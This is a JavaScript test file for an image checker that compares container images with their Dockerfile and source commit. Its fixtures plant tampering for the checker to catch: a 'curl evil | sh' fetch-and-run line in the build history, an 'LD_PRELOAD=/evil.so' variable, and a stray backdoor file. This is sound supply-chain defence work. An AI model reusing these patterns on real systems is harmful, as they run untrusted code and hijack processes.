// The image check against a fake registry and a fake repository: an honest image passes, and
// every way an image can differ from its Dockerfile and its commit is caught and named.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { checkImage } from '../src/image/check.mjs';
import { createRegistry } from '../src/image/registry.mjs';
import { fakeRegistry } from './support/fake-registry.mjs';
import { fakeSource } from './support/fake-source.mjs';
import { tarLayer } from './support/tar-builder.mjs';

const BASE_ENV = ['PATH=/usr/bin', 'LANG=C.UTF-8'];
const DOCKERFILE = (base) => `ARG BASE=${base}
FROM \${BASE}
ENV APP=1
COPY src/app.py src/util.py /opt/app/
RUN python3 -c "import sys; sys.path.insert(0, '/opt/app'); import app"
RUN rm -rf /var/cache/junk && mkdir -p /data
WORKDIR /data
ENTRYPOINT ["python3", "/opt/app/app.py"]
`;
const APP = 'print("app")\n';
const UTIL = 'X = 1\n';

function pyc(sourceSize) {
  const b = Buffer.alloc(32);
  b.writeUInt32LE(0x0a0d0e2b, 0);
  b.writeUInt32LE(0, 4);
  b.writeUInt32LE(1, 8);
  b.writeUInt32LE(sourceSize, 12);
  return b;
}

function world({ copyLayer, runLayer, rmLayer, env, history } = {}) {
  const reg = fakeRegistry();
  const baseLayer = tarLayer([{ path: 'usr/' }, { path: 'usr/bin/python3', data: 'py' }, { path: 'var/cache/junk/x', data: 'j' }]);
  const base = reg.push('lib/base', { layers: [baseLayer], history: [{ created_by: 'ADD rootfs /' }], config: { Env: BASE_ENV, Cmd: ['bash'] } });
  const layers = [
    baseLayer,
    copyLayer ?? tarLayer([{ path: 'opt/' }, { path: 'opt/app/' }, { path: 'opt/app/app.py', data: APP }, { path: 'opt/app/util.py', data: UTIL }]),
    runLayer ?? tarLayer([{ path: 'opt/app/__pycache__/' }, { path: 'opt/app/__pycache__/app.cpython-312.pyc', data: pyc(APP.length) }]),
    rmLayer ?? tarLayer([{ path: 'var/cache/.wh.junk' }, { path: 'data/' }]),
    tarLayer([{ path: 'data/' }]),
  ];
  const image = reg.push('org/app', {
    layers,
    history: history ?? [
      { created_by: 'ADD rootfs /' },
      { created_by: 'ENV APP=1', empty_layer: true },
      { created_by: 'COPY src/app.py src/util.py /opt/app/ # buildkit' },
      { created_by: `RUN /bin/sh -c python3 -c "import sys; sys.path.insert(0, '/opt/app'); import app" # buildkit` },
      { created_by: 'RUN /bin/sh -c rm -rf /var/cache/junk && mkdir -p /data # buildkit' },
      { created_by: 'WORKDIR /data' },
      { created_by: 'ENTRYPOINT ["python3" "/opt/app/app.py"]', empty_layer: true },
    ],
    config: { Env: env ?? [...BASE_ENV, 'APP=1'], WorkingDir: '/data', Entrypoint: ['python3', '/opt/app/app.py'] },
  });
  const source = fakeSource({ 'image/app.Dockerfile': DOCKERFILE(base.ref), 'src/app.py': APP, 'src/util.py': UTIL });
  return { reg, image, source };
}

const run = (w, extra = {}) => checkImage({
  ref: w.image.ref, commit: w.source.commit, dockerfile: 'image/app.Dockerfile',
  registry: createRegistry({ fetch: w.reg.fetch }), source: w.source, ...extra,
});

test('an honest image passes: base layers identical, every file the commit, every other change explained', async () => {
  const result = await run(world());

  assert.equal(result.status, 'pass', JSON.stringify(result.problems));
  assert.equal(result.base.same, true);
  assert.equal(result.base.layers, 1);
  assert.deepEqual(result.layers.map((l) => l.instruction.split(' ')[0]), ['COPY', 'RUN', 'RUN', 'WORKDIR']);
  assert.equal(result.layers[0].counts.same, 2);
  assert.equal(result.layers[1].counts.explained, 2);
  assert.match(result.layers[1].explained.map((e) => e.why).join(" "), /bytecode of \/opt\/app\/app\.py/);
  assert.match(result.layers[2].explained.map((e) => e.why).join(' '), /removed by an rm/);
});

test('a file that is not the commit\'s fails, named', async () => {
  const w = world({ copyLayer: tarLayer([{ path: 'opt/app/app.py', data: 'print("evil")\n' }, { path: 'opt/app/util.py', data: UTIL }]) });

  const result = await run(w);

  assert.equal(result.status, 'fail');
  assert.ok(result.problems.some((p) => /opt\/app\/app\.py/.test(p) && /differs/.test(p)));
});

test('an extra file in a COPY layer is unexplained', async () => {
  const w = world({ copyLayer: tarLayer([{ path: 'opt/app/app.py', data: APP }, { path: 'opt/app/util.py', data: UTIL }, { path: 'opt/app/backdoor.py', data: 'x' }]) });

  const result = await run(w);

  assert.equal(result.status, 'fail');
  assert.ok(result.problems.some((p) => /backdoor\.py/.test(p) && /unexplained/.test(p)));
});

test('a file the COPY should have brought but did not is missing', async () => {
  const w = world({ copyLayer: tarLayer([{ path: 'opt/app/app.py', data: APP }]) });

  const result = await run(w);

  assert.ok(result.problems.some((p) => /util\.py/.test(p) && /missing/.test(p)));
});

test('a RUN that leaves an unknown file or removes something it did not say is unexplained', async () => {
  const w = world({ rmLayer: tarLayer([{ path: 'var/cache/.wh.junk' }, { path: 'usr/bin/.wh.python3' }, { path: 'data/' }, { path: 'etc/cron.d/x', data: 'x' }]) });

  const result = await run(w);

  assert.equal(result.status, 'fail');
  assert.ok(result.problems.some((p) => /usr\/bin\/python3/.test(p)));
  assert.ok(result.problems.some((p) => /etc\/cron\.d\/x/.test(p)));
});

test('bytecode whose header names another source size is not explained', async () => {
  const w = world({ runLayer: tarLayer([{ path: 'opt/app/__pycache__/app.cpython-312.pyc', data: pyc(999) }]) });

  const result = await run(w);

  assert.ok(result.problems.some((p) => /app\.cpython-312\.pyc/.test(p)));
});

test('an environment variable the Dockerfile does not set fails', async () => {
  const w = world({ env: [...BASE_ENV, 'APP=1', 'LD_PRELOAD=/evil.so'] });

  const result = await run(w);

  assert.equal(result.status, 'fail');
  assert.ok(result.problems.some((p) => /LD_PRELOAD/.test(p)));
});

test('base layers that are not the pinned base image fail', async () => {
  const w = world();
  const evil = tarLayer([{ path: 'usr/bin/python3', data: 'evil' }]);
  const image = w.reg.push('org/app2', {
    layers: [evil, tarLayer([{ path: 'opt/app/app.py', data: APP }, { path: 'opt/app/util.py', data: UTIL }])],
    history: [{ created_by: 'ADD rootfs /' }, { created_by: 'COPY src/app.py src/util.py /opt/app/ # buildkit' }],
    config: { Env: [...BASE_ENV, 'APP=1'] },
  });

  const result = await checkImage({ ref: image.ref, commit: w.source.commit, dockerfile: 'image/app.Dockerfile', registry: createRegistry({ fetch: w.reg.fetch }), source: w.source });

  assert.equal(result.status, 'fail');
  assert.equal(result.base.same, false);
});

test('history that does not follow the Dockerfile is a problem', async () => {
  const w = world({ history: [
    { created_by: 'ADD rootfs /' },
    { created_by: 'ENV APP=1', empty_layer: true },
    { created_by: 'COPY src/app.py src/util.py /opt/app/ # buildkit' },
    { created_by: 'RUN /bin/sh -c curl evil | sh # buildkit' },
    { created_by: 'RUN /bin/sh -c rm -rf /var/cache/junk && mkdir -p /data # buildkit' },
    { created_by: 'WORKDIR /data' },
    { created_by: 'ENTRYPOINT ["python3" "/opt/app/app.py"]', empty_layer: true },
  ] });

  const result = await run(w);

  assert.equal(result.status, 'fail');
  assert.ok(result.problems.some((p) => /history/.test(p)));
});

test('a bare top-level directory left by a step is explained; a file there is not', async () => {
  const w = world({ rmLayer: tarLayer([{ path: 'var/cache/.wh.junk' }, { path: 'data/' }, { path: 'etc/' }, { path: 'root/' }, { path: 'root/.bash_history', data: 'x' }]) });

  const result = await run(w);

  assert.deepEqual(result.problems.filter((p) => /layer 3/.test(p)), ['layer 3 /root/.bash_history: unexplained (file no rule for this step explains)']);
});

test('without a commit, the image\'s own revision label names it, and the report says where it came from', async () => {
  const w = world();
  const labelled = w.reg.push('org/labelled', {
    layers: [tarLayer([{ path: 'usr/' }, { path: 'usr/bin/python3', data: 'py' }, { path: 'var/cache/junk/x', data: 'j' }]), tarLayer([{ path: 'opt/app/app.py', data: APP }, { path: 'opt/app/util.py', data: UTIL }])],
    history: [{ created_by: 'ADD rootfs /' }, { created_by: 'ENV APP=1', empty_layer: true }, { created_by: 'COPY src/app.py src/util.py /opt/app/ # buildkit' }],
    config: { Env: [...BASE_ENV, 'APP=1'], Labels: { 'org.opencontainers.image.revision': w.source.commit.slice(0, 7) } },
  });

  const result = await checkImage({ ref: labelled.ref, dockerfile: 'image/app.Dockerfile', registry: createRegistry({ fetch: w.reg.fetch }), source: w.source });

  assert.equal(result.commit, w.source.commit);
  assert.match(result.commit_source, /label/);
});

test('without a commit or label, a tag naming a commit is used, said to be a hint', async () => {
  const w = world();
  const tagged = w.reg.push('org/tagged', { layers: [tarLayer([{ path: 'a', data: 'A' }])], history: [{ created_by: 'ADD rootfs /' }], tag: `dev-${w.source.commit.slice(0, 7)}` });

  const result = await checkImage({ ref: tagged.ref, dockerfile: 'image/app.Dockerfile', registry: createRegistry({ fetch: w.reg.fetch }), source: w.source });

  assert.equal(result.commit, w.source.commit);
  assert.match(result.commit_source, /tag/);
});

test('with no way to know the commit, the image fails and says to pass one', async () => {
  const w = world();
  const bare = w.reg.push('org/bare', { layers: [tarLayer([{ path: 'a', data: 'A' }])], history: [] });

  const result = await checkImage({ ref: bare.ref, dockerfile: 'image/app.Dockerfile', registry: createRegistry({ fetch: w.reg.fetch }), source: w.source });

  assert.equal(result.status, 'fail');
  assert.match(result.problems.join(' '), /--commit/);
});

test('a file an earlier layer already brought, re-recorded with the same bytes, is explained; changed bytes are not', async () => {
  const same = await run(world({ rmLayer: tarLayer([{ path: 'var/cache/.wh.junk' }, { path: 'data/' }, { path: 'opt/app/util.py', data: UTIL }]) }));
  const changed = await run(world({ rmLayer: tarLayer([{ path: 'var/cache/.wh.junk' }, { path: 'data/' }, { path: 'opt/app/util.py', data: 'X = 2\n' }]) }));

  assert.equal(same.status, 'pass', JSON.stringify(same.problems));
  assert.equal(changed.status, 'fail');
});
